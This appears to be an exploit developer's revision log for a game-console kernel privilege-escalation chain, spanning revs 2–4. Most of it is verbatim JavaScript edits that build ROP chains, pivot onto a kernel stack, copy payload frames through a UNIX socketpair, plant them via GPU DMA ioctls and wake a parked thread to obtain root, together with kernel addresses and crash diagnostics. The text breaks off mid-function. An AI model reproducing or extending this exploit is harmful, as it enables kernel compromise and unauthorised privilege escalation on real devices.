# Plant delivery — socketpair copy-fd lifecycle (2026-12-17, rev 2)

**Target:** `native/boot.js` (pass loop), `native/call.js` (`native_call`), `native/rop.js`,
`poc/dce_cap62.js` (`poc_run`/`poc_run2`/`poc_copy_setup`, read-only — specs only).
**Goal:** resolve the socketpair copy fds and deliver the arena→WBUF plant copy without the
premature-`native_call` crash.

---

## Verdict

**`native_call` ANYWHERE before BATCH1 is a dead end** (on-console confirmed):
- **pre-loop (boot.js:356):** cold pivot (no capture pass warmed it) → corruption → crash at
  the next `CAL_ADD`.
- **mid-pass-2 (after C1_SAVE, before poc_run):** `native_call`'s self-contained
  `arm_stage`/`pack_callback_graph` **re-arms the stage over the loop's pending BATCH1 pivot**
  → HARD CRASH (Main's diagnostic: `COPYFDS ENTER` → `calling socketpair native_call` →
  hard crash, no `returned`/`THREW` beacon).

**Fix (no `native_call`):** emit the socketpair as a **normal syscall in the BATCH1 ROP
chain**; read its copyout fds between pass 2 and pass 3; run the arena→WBUF copy in **BATCH2**
alongside the existing per-reclaim WBUF patches. `boot.js` edits applied + `node --check`
clean. `dce_cap62.js` specs below (operator applies).

---

## Root cause of the mid-pass-2 crash (confirms Main's diagnosis)

`native_call` (call.js:30, default `forced_slot=0`) is a full self-contained
arm→capture→fire→disarm. Its `arm = arm_stage` (call.js:10) calls
`pack_callback_graph(...)` + `stage_write64(STAGE_K, ap)` and its `trigger` fires
`target.sizeAdjust`. Called **inside pass 2 after the loop already did its own
`pack_callback_graph`+`STAGE_K` arm (boot.js:366-367) and computed/saved c1**, `native_call`
re-arms the stage and fires its OWN pivot **on top of the loop's half-prepared BATCH1 arm**.
That nested fire corrupts the pending pivot state → hard crash. (The earlier "warm-up is the
only discriminator" reasoning was wrong: re-arming the live loop pivot is the discriminator,
and no amount of warm-up fixes it. `poc_main` works only because it runs **after** the loop,
when no pass pivot is pending.)

**Conclusion:** the copy fds cannot be produced by any imperative `native_call`/`native_syscall`
before BATCH2. They must come from a syscall executed *by the fire itself*.

---

## New design (no native_call)

```
pass 2  BATCH1 (poc_run):   ... + socketpair(AF_UNIX,SOCK_STREAM,0,COPY_RSV)   [prepended, before shm/reclaim]
        FIRE  -> fds copyout to COPY_RSV[0]=rfd, COPY_RSV[1]=wfd
between 2/3 (boot.js):      poc_copy_resolve()  -> read+validate COPY_RSV -> COPY_FDS
pass 3  BATCH2 (poc_run2):  write(wfd,COPY_SCRATCH,0x500) ; read(rfd,WBUF,0x500)   [copy, at chain head]
                            + existing PIVOT-C st(WBUF+off,val) patches
                            + iocW/iocW2 plant-submit + 100ms GPU-settle + pipe wake
        FIRE
```

### Why BATCH2 is the natural home for the copy (not a 3rd batch)

`poc_run2` **already** builds WBUF inside BATCH2: the `restore_pairs` loop
`c.push(st(WBUF+off, val))` (dce_cap62.js:488) patches per-reclaim kstack VAs into WBUF and
**must precede** the `iocW` plant-submit. The base-image copy belongs immediately before those
patches, in the same batch, so WBUF is built atomically: **copy (base ENTRY/BODY) → PIVOT-C
patches (per-reclaim cells) → plant-submit → settle → wake.** A 3-batch split would strand the
base image in WBUF across an extra pass and fragment this build — worse, not safer.

---

## Verification (Main's three items)

**(a) BATCH2 ordering — OK, with one gate change.** In-order chain `[copy → PIVOT-C patches →
plant-submit → 100ms settle → wake]` satisfies "WBUF filled before the GPU reads it." BUT the
**build-time plant-landed gate** (dce_cap62.js:436-443) reads `COPYLEN`/`WBUF[0]` at *poc_run2
build time* (between pass 2 and 3) and **cannot see a copy that runs later in the same BATCH2**
— it would always read the stale/zero value and ABORT. The literal `COPYLEN==0x500` pre-wake
gate is **incompatible with copy-in-BATCH2** and is handled below (§Gate).

**(b) ROP span — fits.** `RECLAIM=64`, so BATCH1 ≈ 64 `thr_new` + ~30 calls ≈ 94 calls ×
~144 B ≈ 13.5 KB ≪ `ROP_LIMIT` 0x13c00 (81 KB). +1 socketpair is trivial; the 2 copy calls
**leave** BATCH1 (net −1). BATCH2 gains 2 copy calls, also well within budget.

**(c) COPY_RSV / COPY_SCRATCH persistence — OK.** `heap_top = HEAP_OFFSET` is set only at
boot_native_stage entry (boot.js:271), never in the loop; `malloc` advances monotonically
(arena.js:6-13). A `malloc` in `poc_run` (pass 2) is still valid in `poc_copy_resolve` and
`poc_run2` (pass 3). `let COPY_FDS`/`COPY_RSV`/`COPY_SCRATCH` reset per boot_native_stage
(dce_cap62.js reloaded at boot.js:277), so no stale-fd carryover across re-fires.

---

## Gate — the one deviation from "COPYLEN==0x500 stays" (DECISION for Main)

The `COPYLEN==0x500` gate was added (comment dce_cap62.js:437-438) explicitly to catch the
**UDP self-loopback** copy "returning short/EAGAIN." That carrier is dead (bind() = 0xffffffff,
sandbox-blocked). The new carrier is a **synchronous UNIX socketpair**: `write(wfd,buf,0x500)`
on a fresh stream socket with 0x500 (1280 B) ≪ the default stream sockbuf never short-writes or
blocks, and `read(rfd,WBUF,0x500)` returns all 1280 queued bytes. **The short/EAGAIN failure the
gate guarded cannot occur with this carrier.** Its real failure mode is *bad fds*, which is
gated by `poc_copy_resolve` (invalid → `COPY_FDS=null`).

**Recommended (OPTION 2, 2-batch): relocate the gate, don't drop safety.** Replace the
build-time `COPYLEN` gate in `poc_run2` with a `COPY_FDS` null-check: if fds didn't resolve,
emit **no copy, no plant-submit, no wake** (full safe-abort, parked threads stay parked = safe
MISS, never a zero-fire). Keep `store_abs COPYLEN` on the copy so `poc_main` can beacon the
recv length as a **post-fire diagnostic**. The CLEAN-frame gate (sVal/sp80, dce_cap62.js:427-434)
stays unchanged. This honors "never fire zeros into the kstack" via the carrier-appropriate
failure point, and keeps the WBUF build atomic in BATCH2.

**Alternative (OPTION 1, 3-batch):** keep the literal runtime `COPYLEN==0x500` pre-wake gate by
splitting: BATCH2 = copy only; gate reads COPYLEN between pass 3/4; BATCH3 = PIVOT-C patches +
plant-submit + wake. Cost: a **third** real kstack-pivot fire (more panic surface, longer
parked-thread window, stale-GPU-PTE must survive 2 passes), and WBUF is built across two passes.
**Not recommended** — more risk for a gate the new carrier obsoletes.

---

## Edits

### boot.js — APPLIED (both options identical), `node --check` clean

1. Pre-loop hook (ex-boot.js:356) → replaced with a NOTE (no native_call pre/mid loop).
2. Pass-2 `poc_copy_setup()`+`setLineDash` insertion → **reverted** (back to bare `const calls`).
3. Pass-3 (`else` branch), before `poc_run2()`:
   ```
   if (typeof poc_copy_resolve === 'function') {
     try { poc_copy_resolve(); } catch (e) { beacon('COPYFDS', 'resolve threw: ' + String((e && e.message) || e).slice(0, 120)); flush_beacons(); }
   }
   ```

### dce_cap62.js — SPECS (operator applies; verbatim old → new)

**S1 — globals (dce_cap62.js:19).**
OLD:
```
let COPY_FDS = null;   // {rfd,wfd} resolved once by poc_copy_setup (pre-loop); null => copy site emits nothing => plant-landed gate safe-ABORTs
```
NEW:
```
let COPY_FDS = null;    // {rfd,wfd} resolved once by poc_copy_resolve (between pass 2 and 3); null => no copy/plant/wake => safe-ABORT
let COPY_RSV = 0;       // arena buf for socketpair()'s int rsv[2] copyout (rfd,wfd); filled by the BATCH1 socketpair, read by poc_copy_resolve
let COPY_SCRATCH = 0;   // arena buf (0x500) prefilled with the ENTRY/BODY restore-frame image; shipped to WBUF by the BATCH2 copy
```

**S2 — prepend socketpair into BATCH1 (dce_cap62.js:146).**
OLD:
```
  c.push(sc(SYSCALL.open, [(() => { const d = malloc(16); write_string(d, '/dev/null'); return d; })(), 0, 0], { store_abs: [DIAG] }));
```
NEW:
```
  c.push(sc(SYSCALL.open, [(() => { const d = malloc(16); write_string(d, '/dev/null'); return d; })(), 0, 0], { store_abs: [DIAG] }));
  // COPY-FD SOURCE: a NORMAL socketpair() in the BATCH1 chain (no native_call). AF_UNIX/SOCK_STREAM are synchronous
  // sockbuf copies; the two fds copyout to COPY_RSV[0]/[1]. Placed before the shm free/reclaim so its socket/mbuf
  // allocs cannot perturb the order-0 page reclaim. poc_copy_resolve() reads the fds between pass 2 and pass 3.
  if (TERMTEST && DOFIRE) {
    COPY_RSV = COPY_RSV || malloc(8);
    c.push(sc(SYSCALL.socketpair, [AF_UNIX, SOCK_STREAM, 0, COPY_RSV]));
  }
```

**S3 — replace `poc_copy_setup` with `poc_copy_resolve` (dce_cap62.js:87-107, the whole function incl. its 4-line header comment).**
OLD:
```
// Pre-loop setup (called from boot.js's hook BEFORE the capture/fire loop). Create a UNIX socketpair and resolve
// BOTH fds from the kernel copyout buffer rsv. sys_socketpair (0x8073a6e0) is ungated (bind's block is in
// kern_bind, not the socket layer); write/read on the unix fds are synchronous sockbuf copies (soo_write/soo_read).
// Self-contained native_call (its own capture) BEFORE the pass loop so it never corrupts the per-pass arm sets.
function poc_copy_setup() {
  if (!DOFIRE) return;                 // only the fire pass needs the plant copy
  const t = native_context.targets;
  const rsv = malloc(8);               // int rsv[2]
  for (let i = 0; i < 4; i++) {        // retry covers cold-start capture instability
    let rc = -1n;
    try { rc = native_call(t.syscall_wrapper, [AF_UNIX, SOCK_STREAM, 0, rsv], RESULT_OFF, SYSCALL.socketpair); }
    catch (e) { continue; }
    const rfd = u32(read32(Number(rsv))), wfd = u32(read32(Number(rsv) + 4));   // LIVE kernel VA (copyout target), not stage_view
    if ((rc & 0xffffffffn) === 0n && rfd !== wfd && rfd > 2 && rfd < COPY_FD_MAX && wfd > 2 && wfd < COPY_FD_MAX) {
      COPY_FDS = { rfd: rfd, wfd: wfd };
      beacon('COPYFDS', 'socketpair OK rfd=' + rfd + ' wfd=' + wfd + ' rc=0'); flush_beacons();
      return;
    }
  }
  beacon('COPYFDS', 'socketpair FAILED => COPY_FDS=null => fire will safe-ABORT (no zero-fire)'); flush_beacons();
}
```
NEW:
```
// Between-pass resolve (called from boot.js AFTER BATCH1 fires, BEFORE poc_run2 builds BATCH2). BATCH1's prepended
// socketpair() copied rfd/wfd into COPY_RSV; read them back via the arbitrary-read primitive and validate into
// COPY_FDS. NO native_call -- any native_call before BATCH2 is a dead end (cold pre-loop = CAL crash; warm mid-pass-2
// re-arms the live pivot = hard crash). On failure COPY_FDS stays null => poc_run2 emits no copy/plant/wake (safe MISS).
function poc_copy_resolve() {
  if (!DOFIRE) return;
  if (COPY_FDS !== null) return;       // one-shot
  if (!COPY_RSV) { beacon('COPYFDS', 'resolve: COPY_RSV unset => COPY_FDS=null => safe-ABORT'); flush_beacons(); return; }
  const rfd = u32(read32(Number(COPY_RSV))), wfd = u32(read32(Number(COPY_RSV) + 4));   // socketpair copyout (malloc zeroes => 0/0 on fail)
  if (rfd !== wfd && rfd > 2 && rfd < COPY_FD_MAX && wfd > 2 && wfd < COPY_FD_MAX) {
    COPY_FDS = { rfd: rfd, wfd: wfd };
    beacon('COPYFDS', 'socketpair OK rfd=' + rfd + ' wfd=' + wfd); flush_beacons();
    return;
  }
  beacon('COPYFDS', 'resolve FAILED rfd=' + rfd + ' wfd=' + wfd + ' => COPY_FDS=null => safe-ABORT (no zero-fire)'); flush_beacons();
}
```

**S4 — poc_run: keep scratch malloc+prefill, make it global, drop the copy syscalls (dce_cap62.js:180-189).**
OLD:
```
  let copy_scratch = 0;
  if (TERMTEST && DOFIRE) {
    copy_scratch = malloc(0x500);
    // BIND-FREE SYNCHRONOUS arena->WBUF plant copy via the UNIX socketpair resolved pre-loop (COPY_FDS). shm
    // pread/pwrite STALLED the batch on-console; UNIX write/read are genuine synchronous sockbuf copies. If
    // COPY_FDS is null (setup failed), emit NOTHING => COPYLEN unseeded => BATCH2 plant-landed gate ABORTs.
    if (COPY_FDS) {
      c.push(sc(SYSCALL.write, [COPY_FDS.wfd, copy_scratch, 0x500]));                 // arena -> peer sockbuf
      c.push(sc(SYSCALL.read, [COPY_FDS.rfd, WBUF, 0x500], { store_abs: [COPYLEN] })); // sockbuf -> WBUF (capture rax for the gate)
    }
  }
```
NEW:
```
  // Allocate the plant-image scratch in BATCH1 (persists in the arena); the ENTRY/BODY restore frame is write64'd into
  // it below. The arena->WBUF copy itself moves to BATCH2 (poc_run2) because the socketpair fds are not known until
  // poc_copy_resolve runs between pass 2 and pass 3.
  if (TERMTEST && DOFIRE) {
    COPY_SCRATCH = COPY_SCRATCH || malloc(0x500);
  }
```

**S5 — poc_run: the ROUTE B prefill must target the global (dce_cap62.js:386-387).**
OLD:
```
    for (let i = 0; i < ENTRY.length; i++) write64(copy_scratch + i * 8, ENTRY[i]);
    for (let i = 0; i < BODY.length; i++) write64(copy_scratch + 0x100 + i * 8, BODY[i]);
```
NEW:
```
    for (let i = 0; i < ENTRY.length; i++) write64(COPY_SCRATCH + i * 8, ENTRY[i]);
    for (let i = 0; i < BODY.length; i++) write64(COPY_SCRATCH + 0x100 + i * 8, BODY[i]);
```

**S6 — poc_run2: relocate the gate (dce_cap62.js:436-444, the `{ const rxlen … }` block).**
OLD:
```
  {
    const rxlen = u32(read32(Number(COPYLEN)));
    const wb0 = (BigInt(u32(read32(Number(WBUF) + 4))) << 32n) | BigInt(u32(read32(Number(WBUF))));
    const wantE0 = (G_POPRSP + SLIDE) & 0xffffffffffffffffn;
    if (rxlen !== 0x500 || wb0 !== wantE0) {
      beacon_sync('FIRE', 'BATCH2 PLANT-MISSING -> ABORT (no wake, SAFE MISS): preadlen=0x' + rxlen.toString(16) + '(want 0x500) WBUF[0]=0x' + wb0.toString(16) + '(want 0x' + wantE0.toString(16) + ') => arena->WBUF shm copy did not land; NOT firing zeros into the kstack');
      return [];
    }
    beacon_sync('FIRE', 'BATCH2 plant=LANDED (recvlen=0x' + rxlen.toString(16) + ' WBUF[0]=0x' + wb0.toString(16) + ') -> planting then firing wake');
  }
```
NEW:
```
  // PLANT-SOURCE GATE (relocated 2026-12-17): the arena->WBUF copy now runs INSIDE this batch (chain head below), so
  // the old build-time COPYLEN/WBUF[0] read cannot observe it. The UDP-era short/EAGAIN failure that gate guarded
  // cannot occur with the SYNCHRONOUS UNIX socketpair (0x500 < sockbuf => write never short, read returns all queued);
  // the real failure mode is bad fds, already gated by poc_copy_resolve. Require COPY_FDS resolved before any
  // plant/wake; if null, emit nothing (no copy, no plant, no wake) => parked threads stay parked = safe MISS.
  if (!COPY_FDS) {
    beacon_sync('FIRE', 'BATCH2 no COPY_FDS (socketpair resolve failed) -> ABORT (no plant, no wake, SAFE MISS)');
    return [];
  }
  beacon_sync('FIRE', 'BATCH2 gate=CLEAN + COPY_FDS ok -> copy then plant then wake');
```

**S7 — poc_run2: add the copy at the chain head, before the PIVOT-C patches (dce_cap62.js:486-488).**
OLD:
```
  const c = [];
  // PIVOT-C PATCH: overwrite C_MAGIC in the WBUF ENTRY with this reclaim's body kstack VA C via store_rax ROP writes
  // (write64 can't — WBUF is outside the stage arena). MUST precede iocW (the ENTRY plant).
  for (const [off, val] of restore_pairs) c.push(st(WBUF + BigInt(off), val));
```
NEW:
```
  const c = [];
  // ARENA->WBUF PLANT COPY (relocated from BATCH1): ship the 0x500 ENTRY/BODY base image from COPY_SCRATCH to WBUF via
  // the synchronous UNIX socketpair resolved by poc_copy_resolve. MUST precede the PIVOT-C patches below (which
  // overwrite specific WBUF cells with per-reclaim VAs) and the iocW/iocW2 plant-submit. COPY_FDS is non-null here
  // (gated above). store_abs COPYLEN keeps the recv length for a post-fire diagnostic.
  c.push(sc(SYSCALL.write, [COPY_FDS.wfd, COPY_SCRATCH, 0x500]));                 // arena -> peer sockbuf
  c.push(sc(SYSCALL.read, [COPY_FDS.rfd, WBUF, 0x500], { store_abs: [COPYLEN] })); // sockbuf -> WBUF base image
  // PIVOT-C PATCH: overwrite C_MAGIC in the WBUF ENTRY with this reclaim's body kstack VA C via store_rax ROP writes
  // (write64 can't — WBUF is outside the stage arena). MUST precede iocW (the ENTRY plant).
  for (const [off, val] of restore_pairs) c.push(st(WBUF + BigInt(off), val));
```

**S8 (optional, diagnostic) — poc_main:** read `COPYLEN`/`WBUF[0]` post-fire and
`beacon('COPY', 'recvlen=0x'+u32(read32(Number(COPYLEN))).toString(16)+' WBUF0=...')` to keep
the plant-landed signal visible (no longer a gate, just telemetry).

---

## On-console expectation

`C1_SAVE` → `COPYFDS socketpair OK rfd=.. wfd=..` (between pass 2/3) → `BATCH2 gate=CLEAN +
COPY_FDS ok` → `BATCH2 pivot ... restores=N` → wake → cap62/root. A bad-fd path logs
`resolve FAILED`/`no COPY_FDS` and safe-aborts (no wake, no panic).

## rev 3 — build-vs-fire-time scan bug (on-console panic after copy landed)

**On-console (rev 2 applied):** `C1_SAVE → COPYFDS socketpair OK rfd=8 wfd=9 → BATCH2 gate=CLEAN
+ COPY_FDS ok → copy then plant then wake` — fds + copy WORK. But `BATCH2 pivot ... restores=0`
→ `TRIG_PRE pass=3` → PANIC (HDMI No Signal).

**Root cause (build-vs-fire ordering):** `poc_run2`'s restore scan (dce_cap62.js:456-465) reads
the frame template with `const wb = Number(WBUF); r64(wb+off)` at **poc_run2 BUILD time** (JS) to
find the `C_MAGIC`/`SVA_MAGIC`/`SVA_M30_MAGIC`/`SAVEDk` placeholders and build `restore_pairs`.
But the arena→WBUF copy we moved to the BATCH2 **chain head** executes at **FIRE time**, *after*
`poc_run2` returns its chain. So at the scan, WBUF is still zero → 0 magics found → `restores=0`
→ the PIVOT-C `st(WBUF+off,val)` patches emit nothing → the planted frame keeps the magic
placeholders → the StableEpilogue restores garbage → panic. The OPTION-2 `COPY_FDS` gate can't
catch this (it checks fd validity, not planted content).

**Fix — two parts, specs below:**

- **S9 — scan the arena SOURCE, not WBUF.** `COPY_SCRATCH` was prefilled with the ENTRY/BODY
  magics at BATCH1 build (S5 `write64`), is byte-identical to what the copy ships to WBUF
  (ENTRY@+0 with C_MAGIC@+8, BODY@+0x100), and is readable via `read32` at build time. Repoint
  the scan read to `COPY_SCRATCH`; the found offsets are identical, so the `st(WBUF+off,val)`
  **writes stay on WBUF** and fire after the copy. Verified: layout matches (S5 prefill
  `COPY_SCRATCH+0`=ENTRY, `COPY_SCRATCH+0x100`=BODY; scan loop `off=0..0x500`).
- **S10 — `restores`/`nc` gate.** Before any plant-submit/wake, require `nc>=1 && nr>=1`; else
  beacon ABORT + `return []` (no fire). Catches the empty-template case that panicked the console.

`COPY_SCRATCH` is guaranteed non-zero at the scan: `poc_run2` top gate `if (!TERMTEST || !DOFIRE
|| NOWAKE) return []` means reaching the scan implies `poc_run` ran its `TERMTEST && DOFIRE`
block that allocates+prefills `COPY_SCRATCH`. The malloc arena (0x18000+) is untouched by the
ROP builds (ROP_H 0x4000..0x13c00) and BATCH1 no longer writes `COPY_SCRATCH` (copy moved to
BATCH2), so the prefilled magics persist from pass-2 build to pass-3 build.

### dce_cap62.js specs (rev 3; operator applies; verbatim old → new)

**S9 — repoint the restore scan to COPY_SCRATCH (dce_cap62.js:456-459).**
OLD:
```
    const wb = Number(WBUF);
    const r64 = (abs) => (BigInt(u32(read32(abs + 4))) << 32n) | BigInt(u32(read32(abs)));
    let nc = 0, nr = 0;
    for (let off = 0x0; off < 0x500; off += 8) {   // ENTRY @ WBUF+0 (C_MAGIC at +8) + body @ WBUF+0x100 (0x500 covers the ~94-cell StableEpilogue body, +SFWRITES slack; WBUF mmap=0x4000)
```
NEW:
```
    // SCAN THE ARENA SOURCE, NOT WBUF (fix 2026-12-17): the arena->WBUF copy runs at FIRE time, AFTER poc_run2 returns
    // its chain, so WBUF is still empty at this BUILD-time scan (=> 0 magics => restores=0 => panic). COPY_SCRATCH was
    // prefilled with the ENTRY/BODY magics at BATCH1 build (S5 write64) and is byte-identical to what the copy ships
    // to WBUF, so the magic offsets match. The st(WBUF+off,...) patches below still target WBUF and fire AFTER the copy.
    const wb = Number(COPY_SCRATCH);
    const r64 = (abs) => (BigInt(u32(read32(abs + 4))) << 32n) | BigInt(u32(read32(abs)));
    let nc = 0, nr = 0;
    for (let off = 0x0; off < 0x500; off += 8) {   // ENTRY @ COPY_SCRATCH+0 (C_MAGIC at +8) + body @ +0x100 (0x500 covers the ~94-cell StableEpilogue body; WBUF mmap=0x4000)
```

**S10 — restores>0 safety gate (dce_cap62.js:466-467, after the pivot beacon, before the block close).**
OLD:
```
    beacon_sync('FIRE', 'BATCH2 pivot C=' + Cval.toString(16) + '(x' + nc + ') S=' + Sval.toString(16) + ' restores=' + nr + ' [S+0x30]orig=' + bb(0x34e8).toString(16) + ' [S+0x80]orig=' + bb(0x3538).toString(16) + ' [S+0x28]=' + bb(0x34e0).toString(16));
  }
```
NEW:
```
    beacon_sync('FIRE', 'BATCH2 pivot C=' + Cval.toString(16) + '(x' + nc + ') S=' + Sval.toString(16) + ' restores=' + nr + ' [S+0x30]orig=' + bb(0x34e8).toString(16) + ' [S+0x80]orig=' + bb(0x3538).toString(16) + ' [S+0x28]=' + bb(0x34e0).toString(16));
    // PLANT-TEMPLATE GATE (2026-12-17): a valid plant needs the C pivot (nc>=1) AND the restore magics (nr>=1). Zero
    // means the scanned template was empty/unfilled (the WBUF-vs-COPY_SCRATCH bug that panicked the console) => the
    // st() patches write nothing => the plant keeps SAVED/C_MAGIC placeholders => epilogue restores garbage => PANIC.
    // Abort before any plant-submit/wake: parked threads stay parked = safe MISS, never a garbage-frame fire.
    if (nc === 0 || nr === 0) {
      beacon_sync('FIRE', 'BATCH2 PLANT-TEMPLATE EMPTY (nc=' + nc + ' nr=' + nr + ') -> ABORT (no plant, no wake, SAFE MISS)');
      return [];
    }
  }
```
(Optional stricter variant: gate `nr < EXPECTED` once the template's fixed magic count is known;
`nr>=1 && nc>=1` is the minimal no-false-abort form and catches the observed panic.)

Both fragments `node --check` + run clean (empty-template path returns `[]`).

## rev 4 — OPTION 1 (3-batch split) to VERIFY the WBUF copyout before the wake

**On-console (rev 3 applied):** `restores=12` (S9 fix WORKS), `gate=CLEAN`, copy+plant+wake all
fired — but the console **panic-rebooted after the wake** (no `TERMCHK SURVIVED`). Prime suspect:
the `read(rfd, WBUF, 0x500)` **copyout to WBUF may not land** (WBUF is the GPU-write/plant buffer;
a kernel copyout to it may fail or land wrong) ⇒ `WBUF[0]` (ENTRY pivot RA, from the copy, not a
PIVOT-C patch) is wrong ⇒ epilogue rets into garbage ⇒ panic. In the 2-batch design this is
**unverifiable**: copy and wake are both fire-time in the same BATCH2, and the build-time read
can't see the copy.

**Fix — 3-batch split so a JS readback PROVES the copy landed before the wake fires:**
```
pass 2  BATCH1 (poc_run):   GPU read + socketpair
2/3     poc_copy_resolve()  -> COPY_FDS
pass 3  BATCH2 (poc_run2):  copy(COPY_SCRATCH->WBUF) + PIVOT-C st() patches   [NO plant-submit, NO wake]
3/4     poc_wbuf_verify()   -> read WBUF[0]==G_POPRSP+slide && COPYLEN==0x500 -> WBUF_LANDED (beacon YES/NO)
pass 4  BATCH3 (poc_run3):  plant-submit(iocW) + GPU-settle + pipe-wake + root proof + munmap   [gated on WBUF_LANDED]
```
`poc_wbuf_verify`'s `WBUF-LANDED` beacon tells us **definitively** whether the socketpair copyout
to WBUF works. If it does not, WBUF delivery must change (copyout to a plain MAP_ANON scratch,
then `st()`/GPU-copy into WBUF) — the beacon decides.

### boot.js — APPLIED, `node --check` clean

- `RESULT_OFF3 = RESULT_OFF + 0x2000` (0x16000), `have_poc3 = typeof poc_run3==='function'`,
  `poc_calls3`; loop bound `(have_poc3 ? 5 : have_poc2 ? 4 : 3)`.
- pass-3 branch `} else {` → `} else if (pass === 3) {`.
- new pass-4 `} else {`: `poc_wbuf_verify()` then `poc_run3()` → `build_call_sequence(..., RESULT_OFF3)`
  (if `poc_run3` returns `[]`, BATCH3 fires getpid-only = safe MISS, no plant/wake).
- post-loop `POC3` reporting mirroring `POC2`.

### dce_cap62.js specs (rev 4; operator applies; verbatim old → new). All fragments `node`-checked.

**G1 — WBUF_LANDED global (after the COPY_SCRATCH line, dce_cap62.js:22).**
OLD:
```
let COPY_SCRATCH = 0;   // arena buf (0x500) prefilled with the ENTRY/BODY restore-frame image; shipped to WBUF by the BATCH2 copy
```
NEW:
```
let COPY_SCRATCH = 0;   // arena buf (0x500) prefilled with the ENTRY/BODY restore-frame image; shipped to WBUF by the BATCH2 copy
let WBUF_LANDED = false; // set by poc_wbuf_verify (between pass 3 and 4): true iff the BATCH2 socketpair copyout to WBUF landed (WBUF[0]==ENTRY[0] && COPYLEN==0x500)
```

**P2a — poc_run2: drop the plant-submit setup (moves to poc_run3). Remove the block between the `st` helper and `const c = [];`.**
OLD:
```
  // PLANT-GATE SPLIT: submit the BATCH1-built DMA packets (CMDW=ENTRY -> P+WOFF+0x30, CMDW2=BODY -> P+WOFF-0x400)
  // via a fresh /dev/gc fd. Only reached on the CLEAN gate.
  const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
  const mkib = (cmdbuf) => {
    const ibd = malloc(16); write32(ibd + 0, 0xc0023f00); write64(ibd + 4, cmdbuf); write32(ibd + 0xc, 7);
    const arg = malloc(16); write32(arg + 0, 0); write32(arg + 4, 1); write64(arg + 8, BigInt(ibd)); return arg;
  };
  const argW = mkib(CMDW), argW2 = mkib(CMDW2);
  const iocW = sc(SYSCALL.ioctl, [0, 0xc0108102, argW]);
  const iocW2 = sc(SYSCALL.ioctl, [0, 0xc0108102, argW2]);
  const wkbuf = malloc(16); write64(wkbuf, 0x4141414141414141n);
  const c = [];
```
NEW:
```
  const c = [];
```

**P2b — poc_run2: truncate the chain after the PIVOT-C patches (BATCH2 = copy + patches only).**
OLD:
```
  for (const [off, val] of restore_pairs) c.push(st(WBUF + BigInt(off), val));
  c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocW, arg: 0 }, { to: iocW2, arg: 0 }] }));
  c.push(iocW);                                             // plant ENTRY -> [S+0x30]
  c.push(iocW2);                                            // plant BODY  -> [C]
  // GPU-SETTLE (plant-vs-wake fix): ioctl 0xc0108102 is ASYNC (rings the doorbell + returns; the GPU executes the
  // DMA-write later). The pipe-wake must fire AFTER the write lands, else the thread wakes on the ORIGINAL frame and
  // re-parks (observed: cap62=-1, ENTRY still =sleepqRA, C_content=0 => plant landed late). The old single-batch
  // design only worked because a whole pass separated plant from wake. 100ms >> GPU ring exec time.
  c.push(st(TSBUF + 0x00n, 0n));
  c.push(st(TSBUF + 0x08n, 100000000n));
  c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                  // GPU-settle: DMA-write lands on the parked kstack BEFORE the wake
  c.push(sc(SYSCALL.write, [PIPEFD + 1, wkbuf, 1]));          // bare pipe wake (CLEAN only) — thread now wakes on the PLANTED frame
  c.push(st(TSBUF + 0x00n, 0n));
  c.push(st(TSBUF + 0x08n, 300000000n));
  c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                  // 300ms dwell
  c.push(sc(SYSCALL.getuid, [], { store_abs: [DIAG + 0x808n] }));   // root proof (cr_ruid)
  c.push(sc(SYSCALL.cap62_oracle, [0, 0], { store_abs: [DIAG + 0x818n] }));  // cap62 oracle (22=ran)
  // FIX A (DanglingResource 2026-12-16): kill the stale userland GPU PTE for P that still aliases the kstack
  // page X post-reclaim. munmap unwires the COW copy (object B); gbase_gvmsw_unmap only clears PTEs + TLB-flush
  // (frees no data page), so X keeps its lone kstack wire and lives => no delayed "freeing wired page" panic.
  c.push(sc(SYSCALL.munmap, [P, SZ]));
  return c;
}
```
NEW:
```
  for (const [off, val] of restore_pairs) c.push(st(WBUF + BigInt(off), val));
  // BATCH2 ENDS HERE (3-batch split 2026-12-17): copy + PIVOT-C patches only, NO plant-submit / NO wake. The GPU
  // plant-submit (iocW) + pipe-wake + root proof + munmap moved to BATCH3 (poc_run3, pass 4), gated on
  // poc_wbuf_verify()'s WBUF_LANDED check between pass 3 and pass 4 -- so the wake never fires unless WBUF[0]/COPYLEN
  // prove the socketpair copyout to WBUF actually landed. WBUF persists (MAP_ANON) across the pass to BATCH3.
  return c;
}
```

**R3 — insert `poc_wbuf_verify` + `poc_run3` immediately before `function poc_step()` (dce_cap62.js:521).**
INSERT (new, before the `// poc_step:` comment / `function poc_step()`):
```
// Between pass 3 (BATCH2) and pass 4 (BATCH3): PROVE the socketpair copyout to WBUF landed before the wake can fire.
// WBUF[0] is ENTRY[0]=G_POPRSP+slide, written ONLY by the copy (never a PIVOT-C patch), so it is a true copy witness;
// COPYLEN holds the read() rax. Sets WBUF_LANDED and beacons the actual values so we can SEE whether copyout works.
function poc_wbuf_verify() {
  WBUF_LANDED = false;
  if (!TERMTEST || !DOFIRE || NOWAKE) return;
  const wb0 = (BigInt(u32(read32(Number(WBUF) + 4))) << 32n) | BigInt(u32(read32(Number(WBUF))));
  const rxlen = u32(read32(Number(COPYLEN)));
  const wantE0 = (G_POPRSP + SLIDE) & 0xffffffffffffffffn;
  WBUF_LANDED = (rxlen === 0x500 && wb0 === wantE0);
  beacon_sync('FIRE', 'WBUF-LANDED=' + (WBUF_LANDED ? 'YES' : 'NO') + ' recvlen=0x' + rxlen.toString(16) + '(want 0x500) WBUF[0]=0x' + wb0.toString(16) + '(want 0x' + wantE0.toString(16) + ')'); flush_beacons();
}

// BATCH 3 (boot.js pass 4): GPU plant-submit (WBUF already holds the verified ENTRY/BODY) + GPU-settle + pipe-wake +
// root proof + stale-PTE munmap. Gated on WBUF_LANDED: if the copyout did not land, return [] => BATCH3 fires only
// the getpid baseline = safe MISS (no plant, no wake, no garbage-frame panic). Submit/settle/wake order + timings
// are unchanged from the old BATCH2 tail.
function poc_run3() {
  if (!TERMTEST || !DOFIRE || NOWAKE) return [];
  if (!WBUF_LANDED) { beacon_sync('FIRE', 'BATCH3 WBUF-NOT-LANDED -> ABORT (no plant, no wake, SAFE MISS)'); flush_beacons(); return []; }
  const t = native_context.targets;
  const sc = (id, args, extra) => Object.assign({ rax: id, address: t.syscall_wrapper, args: args }, extra || {});
  const st = (addr, val) => ({ rax: val, address: t.store_rax, args: [addr] });
